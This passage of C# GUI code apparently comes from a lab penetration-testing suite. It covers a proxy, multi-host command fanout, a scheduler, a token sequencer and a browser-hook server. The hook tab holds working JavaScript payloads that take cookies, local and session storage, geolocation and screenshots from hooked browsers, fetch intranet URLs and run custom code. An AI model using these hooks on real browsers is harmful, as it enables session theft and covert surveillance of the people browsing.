    private void AddUrlToSiteMap(string url, string method, int status)
    {
        if (!Uri.TryCreate(url, UriKind.Absolute, out var uri)) return;
        var hostKey = uri.IsDefaultPort ? uri.Host : $"{uri.Host}:{uri.Port}";
        if (!_siteHostMap.TryGetValue(hostKey, out var host))
        {
            host = new SiteNode { Segment = hostKey, Url = uri.GetLeftPart(UriPartial.Authority) };
            _siteHostMap[hostKey] = host;
            int idx = _siteHostMap.Keys.ToList().IndexOf(hostKey);
            _siteRoots.Insert(Math.Min(idx, _siteRoots.Count), host);
        }
        var node = host;
        foreach (var seg in uri.AbsolutePath.Split('/', StringSplitOptions.RemoveEmptyEntries))
            node = node.Child(seg);
        node.Url = url;
        node.Tag(method, status);
    }

    private void RebuildSiteMap()
    {
        _siteRoots.Clear(); _siteHostMap.Clear();
        foreach (var ex in _proxyItems.Reverse()) AddUrlToSiteMap(ex.Url, ex.Method, ex.Status);
    }

    private void SiteRefresh_Click(object sender, RoutedEventArgs e) => RebuildSiteMap();
    private void SiteClear_Click(object sender, RoutedEventArgs e) { _siteRoots.Clear(); _siteHostMap.Clear(); }

    private void SiteToRepeater_Click(object sender, RoutedEventArgs e)
    {
        if (SiteTree.SelectedItem is not SiteNode n || string.IsNullOrEmpty(n.Url)) { SiteStatus.Text = "Select a URL node."; return; }
        RepUrl.Text = n.Url;
        SiteStatus.Text = "Sent to Repeater: " + n.Url;
    }

    private void SiteTree_SelectionChanged(object sender, RoutedPropertyChangedEventArgs<object> e)
    {
        SiteStatus.Text = (e.NewValue as SiteNode)?.Url ?? "";
    }

    private void ProxyExportCa_Click(object sender, RoutedEventArgs e)
    {
        try { _proxyCa ??= new CertAuthority(CaPath); }
        catch (Exception ex) { ProxyStatus.Text = "CA error: " + ex.Message; return; }
        var dlg = new Microsoft.Win32.SaveFileDialog { FileName = "RangeForge_CA.cer", Filter = "Certificate (*.cer)|*.cer" };
        if (dlg.ShowDialog() != true) return;
        File.WriteAllBytes(dlg.FileName, _proxyCa.ExportCaCer());
        ProxyStatus.Text = $"CA saved to {dlg.FileName}. Import it into 'Trusted Root Certification Authorities' to intercept HTTPS.";
    }

    private void ProxyToRepeater_Click(object sender, RoutedEventArgs e)
    {
        if (ProxyGrid.SelectedItem is not HttpExchange ex) { ProxyStatus.Text = "Select a request first."; return; }
        var idx = ex.RequestText.IndexOf("\r\n\r\n");
        var head = idx >= 0 ? ex.RequestText[..idx] : ex.RequestText;
        var body = idx >= 0 ? ex.RequestText[(idx + 4)..] : "";
        var hl = head.Split("\r\n");
        var fl = hl[0].Split(' ', 2);
        foreach (ComboBoxItem it in RepMethod.Items)
            if ((it.Content?.ToString() ?? "") == fl[0]) RepMethod.SelectedItem = it;
        RepUrl.Text = fl.Length > 1 ? fl[1] : ex.Url;
        RepHeaders.Text = string.Join("\n", hl.Skip(1));
        RepBody.Text = body;
        ProxyStatus.Text = "Sent to Repeater tab.";
    }

    // intercept flow: hold one request at a time, present it editable, await Forward/Drop
    private async Task<InterceptDecision> HandleInterceptAsync(InterceptedRequest req)
    {
        await _interceptGate.WaitAsync();
        try
        {
            var tcs = new TaskCompletionSource<InterceptDecision>(TaskCreationOptions.RunContinuationsAsynchronously);
            _interceptTcs = tcs;
            await Dispatcher.InvokeAsync(() =>
            {
                InterceptBox.Text = BuildEditable(req);
                InterceptForwardBtn.IsEnabled = true;
                InterceptDropBtn.IsEnabled = true;
                InterceptStatus.Text = $"HELD: {req.Method} {req.Url}  — edit and Forward, or Drop";
            });
            var decision = await tcs.Task;
            await Dispatcher.InvokeAsync(() =>
            {
                InterceptForwardBtn.IsEnabled = false;
                InterceptDropBtn.IsEnabled = false;
                InterceptStatus.Text = (_proxy?.Intercept == true) ? "intercept ON — waiting for next request" : "intercept off";
                InterceptBox.Clear();
            });
            return decision;
        }
        finally { _interceptTcs = null; _interceptGate.Release(); }
    }

    private void InterceptForward_Click(object sender, RoutedEventArgs e)
        => _interceptTcs?.TrySetResult(ParseEditable(InterceptBox.Text));

    private void InterceptDrop_Click(object sender, RoutedEventArgs e)
        => _interceptTcs?.TrySetResult(new InterceptDecision { Drop = true });

    private static string BuildEditable(InterceptedRequest req)
    {
        var sb = new System.Text.StringBuilder();
        sb.Append($"{req.Method} {req.Url}\r\n");
        foreach (var h in req.Headers) sb.Append($"{h.Key}: {h.Value}\r\n");
        sb.Append("\r\n");
        if (!string.IsNullOrEmpty(req.Body)) sb.Append(req.Body);
        return sb.ToString();
    }

    private static InterceptDecision ParseEditable(string text)
    {
        var d = new InterceptDecision();
        var lines = text.Replace("\r", "").Split('\n');
        if (lines.Length == 0) return d;
        var fl = lines[0].Split(' ', 2);
        d.Method = fl[0].Trim();
        d.Url = fl.Length > 1 ? fl[1].Trim() : "";
        int i = 1;
        for (; i < lines.Length; i++)
        {
            if (lines[i].Length == 0) { i++; break; }
            var c = lines[i].IndexOf(':');
            if (c > 0) d.Headers.Add(new(lines[i][..c].Trim(), lines[i][(c + 1)..].Trim()));
        }
        d.Body = i < lines.Length ? string.Join("\n", lines.Skip(i)) : "";
        return d;
    }

    // ---------------- RMM tab ----------------

    public sealed class RmmHostRow
    {
        public string Name { get; set; } = "";
        public string Kind { get; set; } = "ssh";
        public string Address { get; set; } = "";
        public bool? Reachable { get; set; }
        public string ReachableText => Reachable is null ? "?" : (Reachable.Value ? "up" : "DOWN");
        public string? Os { get; set; }
        public string? Uptime { get; set; }
        public int? MemMB { get; set; }
        public int? DiskUsedPct { get; set; }
        public string? LastSeen { get; set; }
        public string Alert
        {
            get
            {
                if (Reachable == false) return "UNREACHABLE";
                if (DiskUsedPct is >= 90) return "DISK HIGH";
                return "";
            }
        }
    }

    private async Task LoadRmmAsync()
    {
        var assets = _assetRepo is null ? new Dictionary<string, Asset>()
            : await _assetRepo.LoadAllAsync();
        var rows = _cfg.SshHosts.Select(h =>
        {
            assets.TryGetValue(h.Name, out var a);
            return new RmmHostRow
            {
                Name = h.Name, Kind = h.Kind, Address = $"{h.Username}@{h.Host}",
                Reachable = a?.Reachable, Os = a?.Os, Uptime = a?.Uptime,
                MemMB = a?.MemMB, DiskUsedPct = a?.DiskUsedPct,
                LastSeen = a?.LastSeenUtc?.ToLocalTime().ToString("yyyy-MM-dd HH:mm")
            };
        }).ToList();
        RmmGrid.ItemsSource = rows;
    }

    private async void RmmReload_Click(object sender, RoutedEventArgs e) => await LoadRmmAsync();

    private async void RmmInventory_Click(object sender, RoutedEventArgs e)
    {
        if (_cfg.SshHosts.Count == 0) { RmmStatus.Text = "No hosts configured."; return; }
        RmmStatus.Text = "Collecting inventory…";
        int ok = 0;
        foreach (var h in _cfg.SshHosts)
        {
            try
            {
                var exec = ExecutorFactory.Build(h);
                var asset = await InventoryService.CollectAsync(exec, h.Kind, h.Name, $"{h.Username}@{h.Host}");
                if (_assetRepo is not null) await _assetRepo.UpsertAsync(asset);
                if (asset.Reachable == true) ok++;
                RmmStatus.Text = $"Inventoried {h.Name} ({(asset.Reachable == true ? "up" : "down")})…";
            }
            catch (Exception ex) { AppendOutput($"[rmm] {h.Name}: {ex.Message}"); }
        }
        await LoadRmmAsync();
        RmmStatus.Text = $"Inventory done — {ok}/{_cfg.SshHosts.Count} reachable.";
    }

    private async void RmmRunSelected_Click(object sender, RoutedEventArgs e)
    {
        var sel = RmmGrid.SelectedItems.Cast<RmmHostRow>().Select(r => r.Name).ToHashSet();
        await RmmFanout(_cfg.SshHosts.Where(h => sel.Contains(h.Name)).ToList());
    }

    private async void RmmRunAll_Click(object sender, RoutedEventArgs e)
        => await RmmFanout(_cfg.SshHosts.ToList());

    private async Task RmmFanout(List<SshHostConfig> hosts)
    {
        var cmd = RmmCommand.Text.Trim();
        if (cmd.Length == 0) { RmmStatus.Text = "Enter a command."; return; }
        if (hosts.Count == 0) { RmmStatus.Text = "No hosts selected."; return; }

        RmmOutput.Clear();
        RmmStatus.Text = $"Running on {hosts.Count} host(s)…";
        var sem = new SemaphoreSlim(5);
        var tasks = hosts.Select(async h =>
        {
            await sem.WaitAsync();
            try
            {
                var exec = ExecutorFactory.Build(h);
                var r = await exec.RunAsync(cmd);
                var text = $"===== {h.Name} ({h.Host}) exit={r.ExitCode} =====\n{r.StdOut}" +
                           (string.IsNullOrWhiteSpace(r.StdErr) ? "" : $"[stderr]\n{r.StdErr}") + "\n";
                await Dispatcher.InvokeAsync(() => { RmmOutput.AppendText(text); RmmOutput.ScrollToEnd(); });
            }
            catch (Exception ex)
            {
                await Dispatcher.InvokeAsync(() => RmmOutput.AppendText($"===== {h.Name} ERROR: {ex.Message} =====\n"));
            }
            finally { sem.Release(); }
        }).ToList();
        await Task.WhenAll(tasks);
        RmmStatus.Text = $"Done ({hosts.Count} host(s)).";
    }

    // ---------------- HISTORY tab ----------------

    private async Task LoadHistoryAsync()
    {
        if (_jobRepo is null) return;
        try { HistGrid.ItemsSource = await _jobRepo.ListRecentAsync(300); }
        catch (Exception ex) { HistStatus.Text = "Load failed: " + ex.Message; }
    }

    private async void HistReload_Click(object sender, RoutedEventArgs e) => await LoadHistoryAsync();

    private async Task GenerateHistoryReport(bool pdf)
    {
        if (_jobRepo is null) { HistStatus.Text = "Connect SQL first."; return; }
        var ids = HistGrid.SelectedItems.Cast<JobRow>().Select(j => j.Id).ToList();
        if (ids.Count == 0) { HistStatus.Text = "Select one or more jobs."; return; }
        HistStatus.Text = "Building report…";
        try
        {
            var findings = await _jobRepo.GetFindingsAsync(ids);
            var jobs = HistGrid.SelectedItems.Cast<JobRow>().ToList();
            var title = jobs.Count == 1 ? jobs[0].ToolId : $"{jobs.Count} jobs";
            var target = string.Join(", ", jobs.Select(j => j.Target).Where(t => !string.IsNullOrEmpty(t)).Distinct());
            var template = (HistTemplate.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "standard";
            var outDir = Path.Combine(_repoRoot, "reports", "out");
            var html = ReportGenerator.Build(title, target, "history", findings, outDir, template);
            if (pdf)
            {
                HistStatus.Text = "Rendering PDF…";
                var p = await PdfExporter.ToPdfAsync(html);
                HistStatus.Text = "PDF: " + p;
                System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(p) { UseShellExecute = true });
            }
            else
            {
                HistStatus.Text = "HTML: " + html;
                System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(html) { UseShellExecute = true });
            }
        }
        catch (Exception ex) { HistStatus.Text = "Report failed: " + ex.Message; }
    }

    private async void HistHtml_Click(object sender, RoutedEventArgs e) => await GenerateHistoryReport(false);
    private async void HistPdf_Click(object sender, RoutedEventArgs e) => await GenerateHistoryReport(true);

    // ---------------- SCHEDULER tab ----------------

    private async Task LoadSchedulesAsync()
    {
        if (_schedRepo is null) return;
        try { SchedGrid.ItemsSource = await _schedRepo.ListAsync(); }
        catch (Exception ex) { SchedStatus.Text = "Load failed: " + ex.Message; }
    }

    private void StartScheduler()
    {
        if (_schedTimer is not null) return;
        _schedTimer = new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromSeconds(60) };
        _schedTimer.Tick += async (_, _) => await RunDueSchedulesAsync();
        _schedTimer.Start();
    }

    private async Task RunDueSchedulesAsync()
    {
        if (_schedRepo is null) return;
        List<ScheduleRow> due;
        try { due = await _schedRepo.GetDueAsync(); } catch { return; }
        foreach (var s in due)
        {
            var tool = _registry.Find(s.ToolId);
            if (tool is null) continue;
            try
            {
                var values = string.IsNullOrWhiteSpace(s.ParamsJson)
                    ? new Dictionary<string, string?>()
                    : System.Text.Json.JsonSerializer.Deserialize<Dictionary<string, string?>>(s.ParamsJson) ?? new();
                var runner = new ToolRunner(_cfg, _scopeRepo, _jobRepo, _wordlistRepo);
                AppendOutput($"[scheduler] running '{s.Name}' ({s.ToolId}) on {s.ExecutorName}");
                _ = runner.RunAsync(tool, values, s.ExecutorName, new Progress<string>(AppendOutput), CancellationToken.None);
                await _schedRepo.MarkRanAsync(s.Id, s.IntervalMinutes);
            }
            catch (Exception ex) { AppendOutput($"[scheduler] {s.Name}: {ex.Message}"); }
        }
        if (due.Count > 0) { await LoadSchedulesAsync(); await LoadHistoryAsync(); }
    }

    private async void SchedAdd_Click(object sender, RoutedEventArgs e)
    {
        if (_schedRepo is null) { SchedStatus.Text = "Connect SQL first."; return; }
        if (_selectedTool is null) { SchedStatus.Text = "Select a tool on the Run tab first."; return; }
        var name = string.IsNullOrWhiteSpace(SchedName.Text) ? $"{_selectedTool.Metadata.Name} schedule" : SchedName.Text.Trim();
        int interval = Math.Max(1, int.TryParse(SchedInterval.Text, out var iv) ? iv : 60);
        var values = _formBuilder.ReadValues();
        var executor = ExecutorCombo.SelectedItem as string ?? ToolRunner.LocalName;
        try
        {
            await _schedRepo.CreateAsync(new ScheduleRow
            {
                Name = name, ToolId = _selectedTool.Metadata.Id, ExecutorName = executor,
                ParamsJson = System.Text.Json.JsonSerializer.Serialize(values),
                IntervalMinutes = interval, Enabled = true
            });
            SchedName.Clear();
            await LoadSchedulesAsync();
            SchedStatus.Text = $"Scheduled '{name}' every {interval} min.";
        }
        catch (Exception ex) { SchedStatus.Text = "Add failed: " + ex.Message; }
    }

    private async void SchedToggle_Click(object sender, RoutedEventArgs e)
    {
        if (_schedRepo is null || SchedGrid.SelectedItem is not ScheduleRow s) return;
        await _schedRepo.SetEnabledAsync(s.Id, !s.Enabled);
        await LoadSchedulesAsync();
    }

    private async void SchedDelete_Click(object sender, RoutedEventArgs e)
    {
        if (_schedRepo is null || SchedGrid.SelectedItem is not ScheduleRow s) return;
        await _schedRepo.DeleteAsync(s.Id);
        await LoadSchedulesAsync();
    }

    private async void SchedRunNow_Click(object sender, RoutedEventArgs e)
    {
        if (_schedRepo is null || SchedGrid.SelectedItem is not ScheduleRow s) return;
        var tool = _registry.Find(s.ToolId);
        if (tool is null) { SchedStatus.Text = $"Tool '{s.ToolId}' not loaded."; return; }
        try
        {
            var values = string.IsNullOrWhiteSpace(s.ParamsJson)
                ? new Dictionary<string, string?>()
                : System.Text.Json.JsonSerializer.Deserialize<Dictionary<string, string?>>(s.ParamsJson) ?? new();
            var runner = new ToolRunner(_cfg, _scopeRepo, _jobRepo, _wordlistRepo);
            SchedStatus.Text = $"Running '{s.Name}'…";
            await runner.RunAsync(tool, values, s.ExecutorName, new Progress<string>(AppendOutput), CancellationToken.None);
            await _schedRepo.MarkRanAsync(s.Id, s.IntervalMinutes);
            await LoadSchedulesAsync(); await LoadHistoryAsync();
            SchedStatus.Text = $"Ran '{s.Name}'.";
        }
        catch (Exception ex) { SchedStatus.Text = "Run failed: " + ex.Message; }
    }

    // ---------------- Updates ----------------

    private async void CheckUpdate_Click(object sender, RoutedEventArgs e)
    {
        UpdateStatus.Text = "Checking…";
        var info = await Updater.CheckAsync(UpdateSourceBox.Text.Trim());
        UpdateStatus.Text = info.Message;
        if (info.Available && info.Url is not null &&
            MessageBox.Show($"{info.Message}\n\n{info.Notes}\n\nDownload and run the installer now?",
                "Update available", MessageBoxButton.YesNo, MessageBoxImage.Question) == MessageBoxResult.Yes)
        {
            try { var p = await Updater.DownloadAndRunAsync(info.Url); UpdateStatus.Text = "Launched installer: " + p; }
            catch (Exception ex) { UpdateStatus.Text = "Download failed: " + ex.Message; }
        }
    }

    // ---------------- SEQUENCER tab ----------------

    private CancellationTokenSource? _seqCts;

    private async void SeqStart_Click(object sender, RoutedEventArgs e)
    {
        var url = SeqUrl.Text.Trim();
        if (string.IsNullOrWhiteSpace(url)) { SeqProgress.Text = "Enter a URL."; return; }
        if (!url.StartsWith("http", StringComparison.OrdinalIgnoreCase)) url = "http://" + url;

        var profile = _scopeRepo is null ? null : await _scopeRepo.GetActiveAsync();
        var decision = ScopeGuard.Check(url, profile);
        if (!decision.Allowed) { SeqReport.Text = "BLOCKED by scope:\n" + decision.Reason; return; }

        var pattern = SeqPattern.Text.Trim();
        if (pattern.Length == 0) { SeqProgress.Text = "Enter a cookie name or body regex."; return; }
        var source = (SeqSource.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "Cookie";
        var method = (SeqMethod.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "GET";
        int samples = Math.Clamp(int.TryParse(SeqSamples.Text, out var n) ? n : 100, 2, 2000);
        int threads = Math.Clamp(int.TryParse(SeqThreads.Text, out var th) ? th : 8, 1, 30);

        SeqReport.Clear();
        SeqStopBtn.IsEnabled = true;
        _seqCts = new CancellationTokenSource();
        var ct = _seqCts.Token;

        var tokens = new System.Collections.Concurrent.ConcurrentBag<string>();
        int done = 0, fail = 0;
        SeqProgress.Text = $"0 / {samples}";

        using var handler = new System.Net.Http.HttpClientHandler
        { AllowAutoRedirect = false, UseCookies = false, ServerCertificateCustomValidationCallback = (_, _, _, _) => true };
        using var http = new System.Net.Http.HttpClient(handler) { Timeout = TimeSpan.FromSeconds(15) };
        var sem = new SemaphoreSlim(threads);

        var tasks = Enumerable.Range(0, samples).Select(async _ =>
        {
            await sem.WaitAsync(ct);
            try
            {
                if (ct.IsCancellationRequested) return;
                var tok = await CollectToken(http, method, url, SeqHeaders.Text, SeqBody.Text, source, pattern, ct);
                if (!string.IsNullOrEmpty(tok)) tokens.Add(tok!); else Interlocked.Increment(ref fail);
                await Dispatcher.InvokeAsync(() => SeqProgress.Text = $"{Interlocked.Increment(ref done)} / {samples}");
            }
            catch { Interlocked.Increment(ref fail); }
            finally { sem.Release(); }
        }).ToList();

        try { await Task.WhenAll(tasks); } catch (OperationCanceledException) { }
        SeqStopBtn.IsEnabled = false;
        _seqCts = null;

        var list = tokens.ToList();
        if (list.Count == 0) { SeqReport.Text = $"No tokens extracted ({fail} request(s) yielded nothing). Check the pattern/source."; return; }
        var result = SequencerAnalyzer.Analyze(list);
        SeqReport.Text = result.Report + (fail > 0 ? $"\n({fail} request(s) yielded no token)" : "");
        SeqProgress.Text = $"done — {list.Count} tokens";
    }

    private static async Task<string?> CollectToken(System.Net.Http.HttpClient http, string method, string url,
        string headersText, string body, string source, string pattern, CancellationToken ct)
    {
        using var req = new System.Net.Http.HttpRequestMessage(new System.Net.Http.HttpMethod(method), url);
        foreach (var line in headersText.Split('\n'))
        {
            var t = line.Trim(); var i = t.IndexOf(':');
            if (i <= 0) continue;
            var nm = t[..i].Trim();
            if (nm.Equals("Host", StringComparison.OrdinalIgnoreCase) || nm.StartsWith("Content-", StringComparison.OrdinalIgnoreCase)) continue;
            req.Headers.TryAddWithoutValidation(nm, t[(i + 1)..].Trim());
        }
        if (method == "POST" && body.Length > 0)
            req.Content = new System.Net.Http.StringContent(body, System.Text.Encoding.UTF8, "application/x-www-form-urlencoded");

        using var resp = await http.SendAsync(req, ct);

        if (source.StartsWith("Cookie", StringComparison.OrdinalIgnoreCase))
        {
            if (resp.Headers.TryGetValues("Set-Cookie", out var cookies))
                foreach (var c in cookies)
                {
                    var m = System.Text.RegularExpressions.Regex.Match(c, $@"{System.Text.RegularExpressions.Regex.Escape(pattern)}=([^;]+)");
                    if (m.Success) return m.Groups[1].Value;
                }
            return null;
        }
        var bodyText = await resp.Content.ReadAsStringAsync(ct);
        var bm = System.Text.RegularExpressions.Regex.Match(bodyText, pattern);
        return bm.Success ? (bm.Groups.Count > 1 ? bm.Groups[1].Value : bm.Value) : null;
    }

    private void SeqStop_Click(object sender, RoutedEventArgs e) => _seqCts?.Cancel();

    // ---------------- BeEF tab ----------------

    private void BeefStart_Click(object sender, RoutedEventArgs e)
    {
        if (_beef?.IsRunning == true) { BeefStatus.Text = "already running."; return; }
        int port = int.TryParse(BeefPort.Text, out var p) ? p : 8090;
        bool lan = BeefBindLan.IsChecked == true;

        // B5.1 authorization gate — hooking browsers is only for systems you're authorized to test.
        var msg = lan
            ? "You are about to start the browser-hook server bound to your LAN. Only hook browsers on systems you own or are explicitly authorized to test (your lab).\n\nStart the server?"
            : "Start the browser-hook server (loopback only)? Only for authorized lab use.";
        if (MessageBox.Show(msg, "RangeForge — authorized use only",
            MessageBoxButton.YesNo, MessageBoxImage.Warning) != MessageBoxResult.Yes) return;
        _beef = new BeefServer();
        _beef.OnHook += OnBeefHook;
        _beef.OnUpdate += OnBeefUpdate;
        _beef.OnResult += OnBeefResult;
        try { _beef.Start(port, lan); }
        catch (Exception ex)
        {
            BeefStatus.Text = "Start failed: " + ex.Message + (lan ? "  (LAN bind needs an admin URL ACL)" : "");
            _beef = null; return;
        }
        BeefStopBtn.IsEnabled = true;
        BeefStatus.Text = $"listening — hook at {_beef.HookUrl}";
        BeefSnippet.Text = $"<script src=\"{_beef.HookUrl}\"></script>";
        _beefTimer ??= new System.Windows.Threading.DispatcherTimer { Interval = TimeSpan.FromSeconds(5) };
        _beefTimer.Tick -= BeefTimerTick; _beefTimer.Tick += BeefTimerTick; _beefTimer.Start();
    }

    private void BeefTimerTick(object? s, EventArgs e) => RefreshBeefGrid();

    private void BeefStop_Click(object sender, RoutedEventArgs e)
    {
        _beef?.Stop(); _beefTimer?.Stop();
        BeefStopBtn.IsEnabled = false;
        BeefStatus.Text = "stopped.";
    }

    private void RefreshBeefGrid()
    {
        if (_beef is null) return;
        var sel = (BeefGrid.SelectedItem as HookedBrowser)?.Id;
        BeefGrid.ItemsSource = _beef.Sessions.Values.OrderByDescending(b => b.LastSeen).ToList();
        if (sel != null) BeefGrid.SelectedItem = _beef.Sessions.Values.FirstOrDefault(b => b.Id == sel);
    }

    private void OnBeefHook(HookedBrowser b) => Dispatcher.InvokeAsync(() =>
    {
        BeefStatus.Text = $"hooked {b.Id} ({b.Ip}) — {_beef?.Sessions.Count ?? 0} session(s)";
        RefreshBeefGrid();
        PersistBeefSession(b);
        _notifier.Notify("Browser hooked", $"{b.Id} ({b.Ip}) — {_beef?.Sessions.Count ?? 0} session(s)");
        // B4.1 autorun — run the operator's chosen JS on each newly hooked lab browser.
        if (_beef is not null && BeefAutorun.IsChecked == true && !string.IsNullOrWhiteSpace(BeefAutorunJs.Text))
            _beef.QueueCommand(b.Id, "autorun", BeefAutorunJs.Text);
    });

    private void BeefAutorunChanged(object sender, RoutedEventArgs e)
    {
        _cfg.BeefAutorunEnabled = BeefAutorun.IsChecked == true;
        _cfg.BeefAutorunJs = BeefAutorunJs.Text;
        try { _cfg.Save(); } catch { }
    }

    // B4.3 — consolidate hooked browsers + results into the standard report.
    private void BeefReport_Click(object sender, RoutedEventArgs e)
    {
        if (_beef is null || _beef.Sessions.IsEmpty) { BeefStatus.Text = "No hooked browsers to report."; return; }
        var findings = new List<Finding>();
        foreach (var b in _beef.Sessions.Values)
        {
            findings.Add(new Finding
            {
                Title = $"Hooked browser {b.Id}", Severity = Severity.Medium, Category = "BeEF",
                Source = "beef", Target = b.Ip, Description = $"{b.UserAgent}\nURL: {b.Url}\n{b.DetailsJson}",
                ReproSteps = "Browser loaded the RangeForge hook.js in the lab."
            });
            foreach (var c in b.History.Where(c => c.Result is not null))
                findings.Add(new Finding
                {
                    Title = $"{b.Id}: {c.Module}", Severity = Severity.Info, Category = "BeEF",
                    Source = "beef", Target = b.Ip, Description = c.Result, Response = c.Result
                });
        }
        try
        {
            var outDir = Path.Combine(_repoRoot, "reports", "out");
            var html = ReportGenerator.Build("BeEF Session", "hooked browsers", "beef", findings, outDir);
            BeefStatus.Text = "report: " + html;
            System.Diagnostics.Process.Start(new System.Diagnostics.ProcessStartInfo(html) { UseShellExecute = true });
        }
        catch (Exception ex) { BeefStatus.Text = "Report failed: " + ex.Message; }
    }

    private void OnBeefUpdate(HookedBrowser b) => Dispatcher.InvokeAsync(() =>
    {
        RefreshBeefGrid();
        PersistBeefSession(b);
    });

    private void OnBeefResult(HookedBrowser b, BeefCommand c) => Dispatcher.InvokeAsync(() =>
    {
        // Screenshot results come back as a data:image URL — save it as a PNG rather than
        // dumping a huge base64 string into the log/SQL.
        if (c.Result is not null && c.Result.StartsWith("data:image", StringComparison.OrdinalIgnoreCase))
        {
            try
            {
                var comma = c.Result.IndexOf(',');
                var bytes = Convert.FromBase64String(c.Result[(comma + 1)..]);
                var dir = Path.Combine(_repoRoot, "reports", "out");
                Directory.CreateDirectory(dir);
                var path = Path.Combine(dir, $"beef_{b.Id}_{DateTime.Now:yyyyMMdd_HHmmss}.png");
                File.WriteAllBytes(path, bytes);
                c.Result = "screenshot saved: " + path;
            }
            catch { c.Result = "screenshot (decode failed)"; }
        }
        if (_beefRepo is not null) _ = _beefRepo.InsertResultAsync(b.Id, c.Module, c.Result ?? "");
        if ((BeefGrid.SelectedItem as HookedBrowser)?.Id == b.Id) RefreshBeefHistory(b);
    });

    private void ShowBeefDetail(HookedBrowser b)
    {
        var sb = new System.Text.StringBuilder();
        sb.AppendLine($"Id        : {b.Id}");
        sb.AppendLine($"IP        : {b.Ip}");
        sb.AppendLine($"Online    : {(b.Online ? "yes" : "no")}");
        sb.AppendLine($"First seen: {b.FirstSeen:yyyy-MM-dd HH:mm:ss}");
        sb.AppendLine($"Last seen : {b.LastSeen:HH:mm:ss}");
        sb.AppendLine($"URL       : {b.Url}");
        try
        {
            using var doc = System.Text.Json.JsonDocument.Parse(string.IsNullOrWhiteSpace(b.DetailsJson) ? "{}" : b.DetailsJson);
            foreach (var prop in doc.RootElement.EnumerateObject())
                sb.AppendLine($"{prop.Name,-10}: {prop.Value}");
        }
        catch { sb.AppendLine(b.DetailsJson); }
        BeefDetail.Text = sb.ToString();
        RefreshBeefHistory(b);
    }

    private void RefreshBeefHistory(HookedBrowser b)
    {
        BeefHistoryLabel.Text = $"Command log — {b.Id}";
        var sb = new System.Text.StringBuilder();
        foreach (var c in b.History)
            sb.AppendLine($"[{c.Module}] {(c.Result is null ? (c.Delivered ? "(running…)" : "(queued)") : c.Result)}");
        BeefHistory.Text = sb.ToString();
    }

    private void PersistBeefSession(HookedBrowser b)
    {
        if (_beefRepo is not null)
            _ = _beefRepo.UpsertSessionAsync(b.Id, b.Ip, b.UserAgent, b.Platform, b.Url, b.DetailsJson, b.FirstSeen, b.LastSeen);
    }

    private void BeefCopy_Click(object sender, RoutedEventArgs e)
    {
        if (!string.IsNullOrEmpty(BeefSnippet.Text)) { try { Clipboard.SetText(BeefSnippet.Text); BeefStatus.Text = "snippet copied."; } catch { } }
    }

    private void BeefGrid_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        if (BeefGrid.SelectedItem is HookedBrowser b) ShowBeefDetail(b);
    }

    private void BeefRun(string module, string js)
    {
        if (_beef is null) { BeefStatus.Text = "Start the server first."; return; }
        if (BeefGrid.SelectedItem is not HookedBrowser b) { BeefStatus.Text = "Select a hooked browser."; return; }
        _beef.QueueCommand(b.Id, module, js);
        BeefStatus.Text = $"queued '{module}' for {b.Id}";
    }

    private void BeefAlert_Click(object sender, RoutedEventArgs e) => BeefRun("alert", "alert('RangeForge hooked this browser');'alerted'");
    private void BeefCookies_Click(object sender, RoutedEventArgs e) => BeefRun("cookies", "document.cookie");
    private void BeefGetUrl_Click(object sender, RoutedEventArgs e) => BeefRun("get-url", "location.href");
    private void BeefLocalStorage_Click(object sender, RoutedEventArgs e) => BeefRun("localStorage", "JSON.stringify(localStorage)");
    private void BeefSessionStorage_Click(object sender, RoutedEventArgs e) => BeefRun("sessionStorage", "JSON.stringify(sessionStorage)");
    private void BeefLinks_Click(object sender, RoutedEventArgs e) => BeefRun("links", "Array.from(document.links).map(function(a){return a.href}).slice(0,200).join('\\n')");
    private void BeefForms_Click(object sender, RoutedEventArgs e) => BeefRun("forms", "Array.from(document.forms).map(function(f){return f.method+' '+f.action+' ['+Array.from(f.elements).map(function(el){return el.name||el.type}).join(',')+']'}).join('\\n')");
    private void BeefPageHtml_Click(object sender, RoutedEventArgs e) => BeefRun("page-html", "document.documentElement.outerHTML.slice(0,8000)");
    private void BeefGeo_Click(object sender, RoutedEventArgs e) => BeefRun("geolocation",
        "navigator.geolocation.getCurrentPosition(function(p){__rf(p.coords.latitude+','+p.coords.longitude+' (+/-'+p.coords.accuracy+'m)')},function(e){__rf('geo denied: '+e.message)});'geo requested (the browser will prompt)'");
    private void BeefScreenshot_Click(object sender, RoutedEventArgs e) => BeefRun("screenshot",
        "(function(){var s=document.createElement('script');s.src='https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js';s.onload=function(){html2canvas(document.body).then(function(cv){__rf(cv.toDataURL('image/png'))})};s.onerror=function(){__rf('screenshot: html2canvas blocked (CSP?)')};document.body.appendChild(s)})();'capturing...'");
    private void BeefFetch_Click(object sender, RoutedEventArgs e)
    {
        var url = Prompt.Show(this, "Fetch internal URL", "URL to fetch from the hooked browser (intranet recon):", "http://");
        if (string.IsNullOrWhiteSpace(url)) return;
        var u = url.Replace("'", "\\'");
        BeefRun("fetch-internal", $"fetch('{u}').then(function(r){{return r.text()}}).then(function(t){{__rf('['+t.length+' bytes]\\n'+t.slice(0,2000))}}).catch(function(e){{__rf('fetch err: '+e)}});'fetching {u}'");
    }
    private void BeefRedirect_Click(object sender, RoutedEventArgs e)
    {
        var url = Prompt.Show(this, "Redirect", "Redirect hooked browser to URL:", "http://");
        if (!string.IsNullOrWhiteSpace(url)) BeefRun("redirect", $"location.href='{url.Replace("'", "\\'")}';'redirecting'");
    }
    private void BeefRunJs_Click(object sender, RoutedEventArgs e)
    {
        if (!string.IsNullOrWhiteSpace(BeefJs.Text)) BeefRun("custom-js", BeefJs.Text);
    }

    // ---------------- TARGETS (workspaces) ----------------

    private async Task LoadTargetsAsync()
    {
        if (_targetRepo is null) return;
        try
        {
            var targets = await _targetRepo.ListAsync();
            var sel = (TgtGrid.SelectedItem as TargetRow)?.Id;
            TgtGrid.ItemsSource = targets;
            var active = targets.FirstOrDefault(t => t.IsActive);
            ApplyActiveTarget(active?.Address);
            if (sel != null) TgtGrid.SelectedItem = targets.FirstOrDefault(t => t.Id == sel);
        }
